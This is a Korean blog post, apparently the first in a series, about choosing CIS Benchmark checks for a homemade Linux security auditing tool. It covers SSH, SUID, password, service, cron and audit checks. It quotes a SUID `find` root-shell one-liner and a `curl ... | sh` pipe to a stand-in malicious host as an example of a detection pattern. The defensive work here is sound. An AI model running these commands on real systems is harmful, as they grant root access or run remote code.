# [linux-security-auditor] Part 1 — 기획 배경과 CIS Benchmark 기반 점검 항목 선정 이유

---

## 들어가며

이 프로젝트를 만들게 된 계기는 단순하다. 보안 인턴십 포트폴리오를 준비하면서 "내가 실제 업무에서 쓸 수 있는 도구를 만들어봤다"는 걸 보여주고 싶었다. 취약점 CTF 풀이나 분석 보고서도 물론 의미 있지만, 실제 인프라 보안 점검이라는 맥락에서 동작하는 코드가 있으면 설명이 훨씬 구체적으로 된다.

공고 키워드가 "보안 진단", "취약점 점검", "인프라 보안"이었기 때문에 자연스럽게 Linux 시스템 보안 점검 도구로 방향을 잡았다. 기존에 LYNIS 같은 도구가 있다는 건 알고 있었지만, 오픈소스 도구를 가져다 쓰는 것과 직접 만드는 건 포트폴리오로서 가치가 완전히 다르다.

---

## 왜 CIS Benchmark인가

보안 점검을 할 때 "무엇을 기준으로 점검할 것인가"는 생각보다 중요한 문제다. 점검자 개인 경험에만 의존하면 항목 선정이 주관적이 되고, 결과에 대한 신뢰성도 낮아진다. 업계에서 실제로 쓰이는 기준을 따르는 게 훨씬 낫다.

그 기준 중 가장 널리 쓰이는 게 **CIS Benchmark(Center for Internet Security Benchmarks)**다.

- NIST, DISA STIG와 함께 3대 시스템 보안 가이드라인으로 꼽힌다
- 전 세계 금융기관, 클라우드 벤더(AWS, GCP, Azure), 기업 보안팀이 실제로 사용
- Level 1 (운영 영향 최소화하면서 보안 강화)과 Level 2 (고보안 환경, 일부 기능 제한 감수)로 나뉜다
- 각 항목이 점검 명령어 + 기대값 + 설정 방법까지 상세히 기술되어 있어 구현 참고로 바로 쓸 수 있다

이 프로젝트에서는 CIS Benchmark for Ubuntu Linux 22.04 LTS (v1.0.0)을 주요 참조 문서로 사용했다. Level 1 범위 내에서, 자동화 점검이 의미 있는 항목들을 선별했다.

---

## 점검 항목 선정 기준

6개 카테고리, 총 27개 점검 항목을 구성했다. 항목 선정 시 고려한 기준은 세 가지다.

**1. 자동화 가능성**  
파일 파싱, 프로세스 열거, 명령 실행 결과 파싱으로 값을 읽어올 수 있어야 한다. 사람이 직접 판단해야 하는 맥락 의존적 항목은 제외했다.

**2. 실제 익스플로잇 연관성**  
단순히 "설정이 있는지"가 아니라, 해당 미설정이 실제 공격 시나리오로 이어지는 항목을 우선했다. SSH PermitRootLogin, SUID GTFOBins, 방화벽 미설정 같은 항목들이 여기에 해당한다.

**3. 점검 결과의 신뢰성**  
False positive가 너무 많으면 실무에서 쓸 수 없다. 예를 들어 SUID 파일 점검에서 `/usr/bin/sudo` 같은 정상 바이너리는 화이트리스트로 처리해서 노이즈를 줄였다.

---

## 카테고리별 선정 이유

### SSH Configuration (CIS 5.2.x)

SSH는 Linux 서버의 주요 원격 접근 경로다. 설정 미흡 하나가 루트 권한 탈취로 직결된다. 공격자 입장에서 가장 먼저 보는 attack surface이기도 하다.

핵심 점검 항목:
- `PermitRootLogin no` — root 직접 로그인 차단. CIS가 Level 1으로 분류하는 이유가 있다
- `PasswordAuthentication no` — 비밀번호 인증 비활성화, 키 기반 인증만 허용
- `MaxAuthTries 4` — brute force 시도 횟수 제한
- `ClientAliveInterval 300` — 유휴 세션 자동 종료
- `PermitEmptyPasswords no` — 비밀번호 없는 계정의 SSH 접속 차단

Protocol 버전 점검은 현대 환경에서는 Protocol 1이 쓰이는 경우가 거의 없지만, 레거시 환경 감사 시 중요하므로 포함했다.

### SUID/SGID Files (CIS 6.1.13-14)

SUID 비트가 설정된 바이너리는 실행 시 해당 파일 소유자의 권한으로 동작한다. 이게 `/usr/bin/find` 같은 유틸리티에 설정되어 있으면 [GTFOBins](https://gtfobins.github.io/)에서 정리된 기법으로 root 권한 상승이 가능하다.

```bash
# 예시: find에 SUID가 설정된 경우
find / -exec /bin/sh -p \; -quit
# -> root shell 획득
```

단순히 "SUID 파일 목록"을 보여주는 것에서 끝내지 않고, GTFOBins 목록과 교차 검증해서 고위험 바이너리를 Critical로 분류한 게 이 점검의 핵심이다.

### Password Policy (CIS 5.4.x)

`/etc/login.defs`와 PAM 설정 파일들을 파싱해서 패스워드 정책을 점검한다.

특히 `ENCRYPT_METHOD`가 MD5면 Critical이다. MD5 해시는 현대 GPU로 초당 수십억 번 크래킹이 가능하다. SHA-512 또는 yescrypt로 설정되어야 한다.

faillock 설정이 없으면 계정 잠금 정책이 없다는 의미다 — 무제한 brute force 허용.

### Services & Open Ports (CIS 2.1, 2.7, 3.5)

실행 중인 서비스 열거 (`systemctl list-units`)와 열린 포트 열거 (`ss -tlnup`)를 결합한다. Telnet, rsh, tftp 등 평문 전송 프로토콜이 활성화되어 있으면 즉시 Critical.

방화벽 상태 점검은 ufw, firewalld, nftables, iptables 네 가지를 모두 확인한다. 클라우드 환경에서는 호스트 레벨 방화벽이 없어도 보안 그룹으로 보호되는 경우가 있지만, 로컬 방화벽이 없으면 방어 심층 원칙(Defense in Depth)을 위반하므로 Critical로 분류했다.

### Cron Jobs (CIS 5.1.x)

cron은 특권 실행 컨텍스트다. root crontab의 잡이 `curl http://malicious.site | sh` 같은 패턴을 포함하고 있다면 이미 침해된 것이다. 패턴 매칭으로 의심스러운 명령을 자동 탐지한다.

`/etc/cron.allow`로 cron 사용 가능 사용자를 whitelist 관리하는 게 CIS 권고사항이다. `/etc/cron.deny`만 있는 경우는 blacklist 모델이라 Warning으로 처리했다.

### Logging & Auditing (CIS 4.x)

auditd가 꺼져 있으면 시스템 콜 레벨의 감사 로그가 없다는 의미다 — 침해 사고 조사(DFIR)가 사실상 불가능해진다. 단순히 서비스 상태만 보는 게 아니라 주요 audit rule이 설정되어 있는지도 확인한다.

```
-w /etc/shadow -p wa         # shadow 파일 변경 감사
-w /etc/passwd -p wa         # passwd 파일 변경 감사
-w /etc/sudoers              # sudoers 변경 감사
-a always,exit -S execve     # 모든 프로그램 실행 감사
```

이 4개가 없으면 기본적인 TTPs(전술, 기법, 절차) 추적이 안 된다.

---

## 다음 글

Part 2에서는 실제 구현 과정과 핵심 코드를 다룬다. 모듈 구조 설계, BaseChecker 추상 클래스, SSH 점검 로직, SUID 화이트리스트 처리 방식 등을 설명할 예정.

소스코드 전체는 [github.com/ruh-r/linux-security-auditor](https://github.com/ruh-r/linux-security-auditor)에서 확인할 수 있다.
